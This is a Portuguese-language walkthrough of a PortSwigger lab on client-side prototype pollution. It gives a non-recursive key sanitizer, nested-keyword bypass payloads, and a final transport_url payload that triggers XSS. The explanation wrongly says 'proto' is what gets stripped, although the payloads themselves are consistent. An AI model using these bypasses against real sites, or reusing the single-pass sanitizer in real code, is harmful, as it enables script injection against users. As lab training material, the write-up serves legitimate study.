# Lab 03 — Client-Side Prototype Pollution via Flawed Sanitization

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/prototype-pollution/client-side/lab-client-side-prototype-pollution-via-flawed-sanitization  
**Categoria:** Prototype Pollution

## Objetivo
Bypassar a sanitização não-recursiva da aplicação e executar XSS via prototype pollution.

## Vulnerabilidade
A aplicação tenta bloquear prototype pollution sanitizando as chaves, removendo strings proibidas (`__proto__`, `prototype`, `constructor`). Porém, a sanitização é aplicada apenas uma vez e não recursivamente. Ao embutir a string proibida dentro dela mesma, após a remoção da ocorrência interna, a string proibida original é reconstituída.

## Passos para resolver
1. Tente o payload padrão (bloqueado):
   ```
   /?__proto__[foo]=bar
   ```
2. Analise a função de sanitização:
   ```javascript
   function sanitizeKey(key) {
       let badProperties = ['__proto__', 'prototype', 'constructor'];
       for (let prop of badProperties) {
           key = key.replaceAll(prop, '');
       }
       return key;
   }
   ```
3. Construa o bypass embutindo a string proibida:
   - `__pro__proto__to__` → após remoção de `proto` do centro → `__proto__`
4. Confirme a poluição no console do DevTools:
   ```javascript
   Object.prototype.foo // deve retornar "bar"
   ```
5. Envie o payload XSS final.

## Payload / Script
```
/?__pro__proto__to__[transport_url]=data:,alert(1);
```

Variações alternativas:
```
/?__pro__proto__to__.foo=bar
/?constconstructorructor[protoprototypetype][foo]=bar
/?constconstructorructor.protoprototypetype.foo=bar
```

## Por que funciona
A função `replaceAll()` remove cada ocorrência da string proibida uma única vez. Ao escrever `__pro__proto__to__`, a string contém `proto` embutida no meio: `__pro[proto]to__`. A sanitização remove `proto`, resultando em `__proto__`. A remoção não é reaplicada sobre o resultado, então a string proibida reconstruída passa pela validação e polui o protótipo normalmente.
